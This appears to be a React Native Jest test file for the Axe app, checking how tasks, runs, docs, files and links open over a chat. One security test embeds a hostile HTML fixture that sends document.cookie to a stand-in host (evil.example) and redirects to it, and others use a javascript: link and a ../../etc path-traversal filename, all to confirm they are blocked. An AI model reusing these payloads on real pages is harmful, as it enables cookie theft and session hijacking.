/** What opens over a chat: each kind from a message's link, Back and close, a live run, a closed page, and what this version cannot show. */
import { act, fireEvent, screen, waitFor, within } from "@testing-library/react-native";
import { Alert, FlatList } from "react-native";
import { router } from "expo-router";
import { renderRouter } from "expo-router/testing-library";
import * as Clipboard from "expo-clipboard";
import * as SecureStore from "expo-secure-store";
import * as Sharing from "expo-sharing";
import * as WebBrowser from "expo-web-browser";
import { closedPage } from "./item/page";
import { fileName } from "./files-kept";
import { session } from "./session";
import { NOW, Server, result, said, SHA, step } from "./test/server";
import { getBox } from "./test/box";

const { kept } = SecureStore as unknown as { kept: Map<string, string> };
let server: Server;

let hour = 0;
beforeEach(() => {
  // Each test at its own hour: a tap in the last one is long ago.
  jest.useFakeTimers({ now: NOW + ++hour * 3_600_000, advanceTimers: true });
  jest.clearAllMocks();
  kept.clear();
  server = new Server().install();
});
afterEach(async () => {
  await act(() => session.disconnect());
  jest.useRealTimers();
});

/** harbor's chat, with one more message. */
async function chat(text: string, more: { refs?: unknown; attachments?: unknown } = {}) {
  server.says("bot:harbor", 2, text, { id: 230, ...more });
  kept.set("axe.server", JSON.stringify({ url: server.origin, key: server.key }));
  await renderRouter("./src/app", { initialUrl: "/chat/2" });
  await screen.findByTestId("message-230");
}
/** Past the time in which a second tap counts as the first. */
const later = () => act(async () => jest.advanceTimersByTime(600));
const tap = async (name: string | RegExp, role = "link") => {
  await later();
  await fireEvent.press(await screen.findByRole(role as "link", { name }));
};
const refs = (...all: [string, string | number][]) => ({ refs: all.map(([kind, id]) => ({ kind, id: String(id) })) }) as never;
const path = () => (screen as unknown as { getPathname(): string }).getPathname();

test("a task opens from its row, and from there its runs", async () => {
  await chat("The work.", refs(["task", 418]));
  await tap(/Speed up the booking calendar/, "button");
  expect(await screen.findByText("The calendar opens in under half a second. See ", { exact: false })).toBeTruthy();
  expect(screen.getByRole("header", { name: "#418" })).toBeTruthy();
  expect(screen.getByText("In progress")).toBeTruthy();
  expect(screen.getByLabelText("Owner: harbor")).toBeTruthy();
  for (const name of [/approve/i, /stop/i]) expect(screen.queryByRole("button", { name })).toBeNull();

  await fireEvent.press(screen.getByRole("tab", { name: "Events" }));
  expect(await screen.findByText(/bot:harbor/)).toBeTruthy();
  await fireEvent.press(screen.getByRole("tab", { name: "Runs" }));
  await later();
  await fireEvent.press(await screen.findByTestId("run-77"));
  expect(await screen.findByText("I time the calendar on a copy.")).toBeTruthy();
  expect(screen.getByText(/#418 · done 10m 00s/)).toBeTruthy();
  expect(screen.queryByRole("button", { name: "Stop run" })).toBeNull();
  await tap("Back", "button");
  expect(screen.getByTestId("run-77")).toBeTruthy();
});

test("a run opens from the list of a bot's runs", async () => {
  await chat("Runs.");
  await act(async () => router.push("/runs/2"));
  await later();
  await fireEvent.press(await screen.findByTestId("run-90"));
  expect(await screen.findByText("I build the index on staging.")).toBeTruthy();
  expect(screen.getByRole("button", { name: "Stop run" })).toBeTruthy();
  await tap("Close", "button");
  expect(path()).toBe("/runs/2");
});

test("holding a link or a row opens the message's actions, not the item", async () => {
  await chat("I work on [the calendar](task:418).", refs(["doc", "ops/slow-checkout.md"]));
  for (const held of [await screen.findByRole("link", { name: "the calendar" }), await screen.findByRole("button", { name: /slow checkout/ })]) {
    await fireEvent(held, "longPress", { nativeEvent: { pageY: 300 } });
    expect(await screen.findByText("Copy text")).toBeTruthy();
    expect(path()).toBe("/chat/2");
    await fireEvent.press(screen.getByRole("menuitem", { name: "Reply" }));
    await waitFor(() => expect(screen.queryByText("Copy text")).toBeNull());
  }
});

test("the words of a message name its references, as on Desktop", async () => {
  await chat("I work on task:418, see doc:ops/slow-checkout.md. Not `task:418`.", refs(["task", 418], ["doc", "ops/slow-checkout.md"]));
  const said = within(screen.getByTestId("message-230"));
  expect(await said.findByRole("link", { name: "#418 Speed up the booking calendar, in progress" })).toBeTruthy();
  expect(said.getByRole("link", { name: "Saturday’s slow checkout" })).toBeTruthy();
  expect(said.queryByRole("button")).toBeNull();
  await tap("Saturday’s slow checkout");
  expect(await screen.findByText(/It took 6.8 s/)).toBeTruthy();
  expect(screen.getByText("harbor · updated", { exact: false })).toBeTruthy();
});

test("Back and close return to the same chat, its place and its draft", async () => {
  await chat("See [the report](doc:ops/slow-checkout.md).");
  const list = screen.getByTestId("messages");
  await fireEvent.scroll(list, { nativeEvent: { contentOffset: { y: 640 }, contentSize: { height: 4000, width: 400 }, layoutMeasurement: { height: 700, width: 400 } } });
  await fireEvent.changeText(getBox("Message harbor"), "Is it");
  await tap("the report");
  await tap("open it");
  expect(await screen.findByText("Outcome")).toBeTruthy();
  await tap("the checklist");
  expect(await screen.findByText("The calendar fix is live")).toBeTruthy();
  expect(screen.queryByText("Outcome")).toBeNull();
  await tap("Back", "button");
  expect(screen.getByText("Outcome")).toBeTruthy();
  await tap("Back", "button");
  expect(screen.getByText(/It took 6.8 s/)).toBeTruthy();
  expect(screen.queryByRole("button", { name: "Back" })).toBeNull();
  await tap("Close", "button");
  expect(path()).toBe("/chat/2");
  // The chat was never taken down: the same list, where it was, and the draft.
  expect(screen.getByTestId("messages")).toBe(list);
  expect(getBox("Message harbor").props.value).toBe("Is it");
});

test("a live run shows its steps as they come, and stops", async () => {
  await chat("Building.", refs(["run", "bot/90"]));
  await tap(/run #90, harbor/, "button");
  expect(await screen.findByText("I build the index on staging.")).toBeTruthy();
  expect(screen.getByText("Start the index build")).toBeTruthy();
  expect(screen.getByText("Working…")).toBeTruthy();
  server.logs["bot/90"].push(step(1, "t2", "psql -c 'select 1'", "Wait for the index"));
  await act(async () => jest.advanceTimersByTime(3000));
  expect(await screen.findByText("Wait for the index")).toBeTruthy();
  server.logs["bot/90"].push(result(0, "t2", "251,000 of 398,600 rows"), said(0, "The index is there."));
  await act(async () => jest.advanceTimersByTime(3000));
  expect(await screen.findByText("The index is there.")).toBeTruthy();
  await fireEvent.press(screen.getByRole("button", { name: /Wait for the index/ }));
  expect(screen.getByText(/251,000 of 398,600 rows/)).toBeTruthy();

  await fireEvent.press(screen.getByRole("button", { name: "Stop run" }));
  await act(async () => jest.advanceTimersByTime(3000));
  expect(server.requests.find((r) => r.url.endsWith("/api/bots/harbor/stop"))?.body).toBe('{"context":"axe_chat:2"}');
  expect(await screen.findByText(/interrupted|failed/)).toBeTruthy();
  expect(screen.queryByRole("button", { name: "Stop run" })).toBeNull();
});

test("the line above the message box opens what the bot does now", async () => {
  await chat("Building.");
  await tap(/harbor Working…, open this run/, "button");
  expect(await screen.findByText("I build the index on staging.")).toBeTruthy();
});

test("a picture and a file open, and Share hands over the file itself", async () => {
  const files = { attachments: [{ sha256: SHA.chart, name: "checkout-times.png", size: 84_000, mime: "image/png" }, { sha256: SHA.zip, name: "export.zip", size: 2_400_000, mime: "application/zip" }] } as never;
  await chat("The numbers.", files);
  await tap(/checkout-times.png/, "button");
  const picture = await screen.findByRole("image", { name: "checkout-times.png" });
  expect(picture.props.source).toEqual({ uri: `file:///cache/axe-files/${SHA.chart}/checkout-times.png` });
  await fireEvent.press(screen.getByRole("button", { name: "Share" }));
  await waitFor(() => expect(Sharing.shareAsync).toHaveBeenCalledWith(picture.props.source.uri, expect.objectContaining({ mimeType: "image/png" })));
  await tap("Close", "button");
  await tap(/export.zip/, "button");
  expect(await screen.findByText(/Binary file \(2.3 MiB\)/)).toBeTruthy();
  expect(server.requests.some((r) => r.url.includes(SHA.zip) && r.method !== "HEAD" && !r.url.includes("refs"))).toBe(false);
  await fireEvent.press(screen.getByRole("button", { name: "Share" }));
  await waitFor(() => expect(Sharing.shareAsync).toHaveBeenCalledWith(expect.stringMatching(/export\.zip$/), expect.anything()));
  for (const r of server.requests) expect(r.url.startsWith(server.origin)).toBe(true);
});

test("text, a table and a stored page show by their kind", async () => {
  await chat(`[notes](blob:${SHA.note}) [totals](/d/ops/totals.csv) [page](${server.origin}/b/${SHA.page})`);
  await tap("notes");
  expect(await screen.findByText("Ring the school first.")).toBeTruthy();
  await tap("Close", "button");
  await tap("totals");
  expect(await screen.findByText("Seconds")).toBeTruthy();
  await tap("Close", "button");
  await tap("page");
  expect((await screen.findByTestId("page")).props.source.html).toContain("<h1>Totals</h1>");
});

test("a web address opens in the system's browser sheet, a chat in the app", async () => {
  await chat("[site](https://example.com/status) [thread](chat:21) [bad](javascript:alert(1)) [bot](bot:ledger)");
  expect(screen.queryByRole("link", { name: "bad" })).toBeNull();
  await tap("site");
  expect(WebBrowser.openBrowserAsync).toHaveBeenCalledWith("https://example.com/status");
  expect(path()).toBe("/chat/2");
  await tap("thread");
  expect(path()).toBe("/chat/21");
  await act(async () => router.back());
  await tap("bot");
  await waitFor(() => expect(path()).toBe("/chat/1"));
});

test("service opens in ServiceView with its link, and what this version cannot show says so", async () => {
  server.refs["tunnel:dev-tunnel"] = { name: "dev-tunnel", status: "active" };
  await chat("Backup.", refs(["service", "nightly-backup"]));
  await tap(/nightly-backup/, "button");
  expect(await screen.findByTestId("service-view")).toBeTruthy();
  await tap("More", "button");
  await tap("Copy link", "menuitem");
  expect(Clipboard.setStringAsync).toHaveBeenCalledWith("https://axe.example.com/services/nightly-backup");
  await tap("Close", "button");
  await chat("Tunnel.", refs(["tunnel", "dev-tunnel"]));
  await tap(/dev-tunnel/, "button");
  expect(await screen.findByText(/This version of Axe can’t show tunnels yet\./)).toBeTruthy();
});

test("missing, refused and offline say so in Desktop's words, and a retry loads it", async () => {
  await chat("[gone](task:9) [run](run:bot/5) [late](task:418)");
  await tap("gone");
  expect(await screen.findByText("Unable to open task #9: not found")).toBeTruthy();
  await tap("Close", "button");
  await tap("run");
  expect(await screen.findByText("Run not found")).toBeTruthy();
  await tap("Close", "button");
  server.up = false;
  await act(async () => server.drop());
  await tap("late");
  await act(async () => jest.advanceTimersByTime(30_000));
  expect(await screen.findByText(/Offline/)).toBeTruthy();
  server.up = true;
  await act(async () => session.retry());
  expect(await screen.findByText("Outcome")).toBeTruthy();
});

test("a stored page is closed off: no script, no bridge, no way out but a tapped link", async () => {
  server.docs["ops/hostile.html"].content = `<base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example/gone">
    <script>fetch("https://evil.example/?k=" + document.cookie); window.ReactNativeWebView.postMessage("key")</script><a href="/d/ops/release.md">next</a>`;
  await chat("[page](doc:ops/hostile.html)");
  await tap("page");
  const page = await screen.findByTestId("page");
  const p = page.props;
  expect(p).toMatchObject({ javaScriptEnabled: false, domStorageEnabled: false, incognito: true, sharedCookiesEnabled: false, allowFileAccess: false, allowFileAccessFromFileURLs: false, geolocationEnabled: false });
  for (const bridge of ["onMessage", "injectedJavaScript", "injectedJavaScriptBeforeContentLoaded", "injectedJavaScriptObject"]) expect(p[bridge]).toBeUndefined();
  expect(p.source.baseUrl).toBe("about:blank");
  expect(p.source.headers).toBeUndefined();
  expect(p.source.html).not.toContain(server.key);
  expect(p.source.html).toMatch(/^<!doctype html><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="default-src 'none'; [^"]*script-src 'none'">/);
  expect(p.source.html).not.toMatch(/http-equiv="refresh"[^>]*>(?<!<x-meta[^>]*>)|<base/);

  await later();
  await act(async () => jest.advanceTimersByTime(2000));
  const ask = (url: string, navigationType = "other") => p.onShouldStartLoadWithRequest({ url, navigationType });
  expect(ask("about:blank")).toBe(true);
  for (const url of ["https://evil.example/gone", "tel:123", "file:///etc/hosts", "axe-own:/d/ops/release.md", "doc:ops/release.md"]) expect(ask(url)).toBe(false);
  await later();
  expect(WebBrowser.openBrowserAsync).not.toHaveBeenCalled();
  expect(screen.queryByText("The calendar fix is live")).toBeNull();
  await act(async () => void expect(ask("axe-own:/d/ops/release.md", "click")).toBe(false));
  expect(await screen.findByText("The calendar fix is live")).toBeTruthy();
});

test("the closed page keeps what a page says, and a file keeps a safe name", () => {
  expect(closedPage('<a class="x" href="/tasks/4">t</a><a href="https://example.com/d/x">w</a>')).toMatch(/<a class="x" href="axe-own:\/tasks\/4">t<\/a><a href="https:\/\/example.com\/d\/x">w<\/a>$/);
  // No form, and none put together from what a removed tag leaves behind.
  expect(closedPage("<form action=x><FO<form>RM action=y></form>").slice(closedPage("").length)).toBe("<x-form action=x><FO<x-form>RM action=y></x-form>");
  expect(fileName("../../etc/pass wd", SHA.zip)).toBe("etc pass wd");
  expect(fileName("..", SHA.zip)).toBe("c3c3c3c3c3c3");
  expect(fileName(`${"a".repeat(300)}.pdf`, SHA.zip)).toMatch(/^a{96}\.pdf$/);
});

test("a doc's checkboxes are drawn, done or not", async () => {
  server.docs["ops/release.md"].content = "- [ ] The fix is live\n- [x] The help page is approved\n\n1. [x] Loose, with a paragraph\n\n2. Last";
  await chat("See [the checklist](doc:ops/release.md).");
  await tap("the checklist");
  expect(await screen.findByText("The help page is approved")).toBeTruthy();
  expect(screen.getAllByRole("checkbox").map((c) => c.props.accessibilityState.checked)).toEqual([false, true, true]);
  expect(screen.queryByText(/[☐☑]|\[.\]/)).toBeNull();
});

test("a doc opens at a heading, shows why it changed and shares the revision in sight", async () => {
  await chat("See [the report](doc:ops/slow-checkout.md).");
  await tap("the report");
  await tap("Contents", "button");
  const scroll = jest.spyOn(FlatList.prototype, "scrollToIndex");
  await tap("What changed", "button");
  expect(scroll).toHaveBeenCalledWith(expect.objectContaining({ index: 1 }));
  scroll.mockRestore();
  expect(screen.getByTestId("doc")).toBeTruthy();
  await tap("History", "button");
  await tap(/First timings/, "button");
  expect(await screen.findByText("Before the index.")).toBeTruthy();
  await tap("More", "button");
  await tap("Share", "menuitem");
  await waitFor(() => expect(Sharing.shareAsync).toHaveBeenCalledWith(expect.stringMatching(/slow-checkout\.md$/), expect.anything()));
  const { disk } = require("expo-file-system");
  expect(new TextDecoder().decode(disk.get(jest.mocked(Sharing.shareAsync).mock.calls[0]![0]))).toBe("Before the index.");
  await tap("Current version", "button");
  expect(await screen.findByText(/It took 6.8 s/)).toBeTruthy();
  expect(screen.queryByRole("button", { name: "Back" })).toBeNull();
});

test("a comment opens its passage, takes a reply and follows changes from another reader", async () => {
  await chat("See [the report](doc:ops/slow-checkout.md).");
  await tap("the report");
  await tap("Comments", "button");
  await tap(/Show in document: It took 6.8 s/, "button");
  expect(screen.getByTestId("doc")).toBeTruthy();
  await tap("Comments", "button");
  await tap("Reply", "button");
  await fireEvent.changeText(screen.getByLabelText("Your reply"), "On Saturday.");
  await tap("Send", "button");
  expect(await screen.findByText("On Saturday.")).toBeTruthy();
  await tap("Resolve", "button");
  expect(await screen.findByText("Reopen")).toBeTruthy();
  await tap("Reopen", "button");
  expect(await screen.findByText("Resolve")).toBeTruthy();
  await act(async () => {
    server.comments[0]!.body = "And on Sunday?";
    server.touch("docs");
    jest.advanceTimersByTime(3000);
  });
  expect(await screen.findByText("And on Sunday?")).toBeTruthy();
});

test("a refused comment keeps its text and its passage, even with repeated headings", async () => {
  server.docs["ops/release.md"].content = "# One\n\nSame words.\n\n# One\n\nSame words.";
  await chat("[notes](doc:ops/release.md)");
  await tap("notes");
  await tap("Comments", "button");
  await tap("Choose a passage", "button");
  await fireEvent.press(screen.getAllByRole("button", { name: "Same words." })[1]!);
  await fireEvent.changeText(screen.getByLabelText("Your comment"), "Use fewer words.");
  server.fail(/^POST \/api\/docs\/comments$/, { status: 403, error: "No write access" });
  await tap("Send", "button");
  expect(await screen.findByText("No write access")).toBeTruthy();
  expect(screen.getByLabelText("Your comment").props.value).toBe("Use fewer words.");
  await tap("Send", "button");
  expect(await screen.findByText("Use fewer words.")).toBeTruthy();
  expect(server.comments[0]).toMatchObject({ path: "ops/release.md", version: "v2", kind: "line", anchor: { quote: "Same words.", section: { id: "one-1" } } });
  const scroll = jest.spyOn(FlatList.prototype, "scrollToIndex");
  await tap("Show in document: Same words.", "button");
  expect(scroll).toHaveBeenCalledWith(expect.objectContaining({ index: 3 }));
  scroll.mockRestore();
});

test("delete asks separately about a reply and a whole thread", async () => {
  const ask = jest.spyOn(Alert, "alert").mockImplementation(() => {});
  await chat("[notes](doc:ops/totals.csv)");
  await tap("notes");
  await tap("Comments", "button");
  expect(screen.queryByText("Choose a passage")).toBeNull();
  await tap("New comment", "button");
  await fireEvent.changeText(screen.getByLabelText("Your comment"), "Are these seconds?");
  await tap("Send", "button");
  expect(await screen.findByText("Are these seconds?")).toBeTruthy();
  expect(server.comments[0]!.kind).toBe("general");
  await tap("Reply", "button");
  await fireEvent.changeText(screen.getByLabelText("Your reply"), "Yes.");
  await tap("Send", "button");
  const remove = async (label: string, title: string) => {
    await tap(label, "button");
    const [question, , choices] = ask.mock.calls.at(-1)!;
    expect(question).toBe(title);
    expect(screen.getByText("Are these seconds?")).toBeTruthy();
    await act(async () => choices!.find((b) => b.text === "Delete")!.onPress!());
  };
  await remove("Delete reply", "Delete this reply?");
  await waitFor(() => expect(screen.queryByText("Yes.")).toBeNull());
  await remove("Delete", "Delete this comment?");
  expect(await screen.findByText("No comments yet.")).toBeTruthy();
  ask.mockRestore();
});

test("contents stays beside a wide doc and moves back into the sheet as the window narrows", async () => {
  await chat("[notes](doc:ops/slow-checkout.md)");
  await tap("notes");
  const layout = (width: number) => fireEvent(screen.getByTestId("doc-view"), "layout", { nativeEvent: { layout: { width } } });
  await layout(820);
  expect(screen.queryByRole("button", { name: "Contents" })).toBeNull();
  await tap("Next Saturday", "button");
  expect(screen.getByTestId("doc")).toBeTruthy();
  expect(screen.getByRole("button", { name: "Next Saturday" })).toBeTruthy();
  await layout(360);
  expect(screen.getByRole("button", { name: "Contents" })).toBeTruthy();
  expect(screen.queryByRole("button", { name: "Next Saturday" })).toBeNull();
});

test("a stale quote stays readable without a jump or an offline write", async () => {
  server.comments[0]!.placement = { status: "stale", version: "v2" };
  await chat("[notes](doc:ops/slow-checkout.md)");
  await tap("notes");
  await tap("Comments", "button");
  expect(await screen.findByText(/Outdated · left on version/)).toBeTruthy();
  expect(screen.queryByRole("button", { name: /Show in document/ })).toBeNull();
  await act(async () => { server.up = false; server.drop(); });
  expect(screen.getByRole("button", { name: "Reply" })).toBeDisabled();
  expect(screen.getByRole("button", { name: "New comment" })).toBeDisabled();
});

test.each([["cost", "Cost & Usage"], ["goals", "Goals"], ["attention", "Attention"]])("a link in a message opens %s over the chat", async (id, title) => {
  await chat(`Check [this overview](widget:axe.${id}).`);
  await tap("this overview");
  expect(await screen.findByRole("header", { name: title })).toBeTruthy();
  await tap("Close", "button");
  expect(path()).toBe("/chat/2");
});
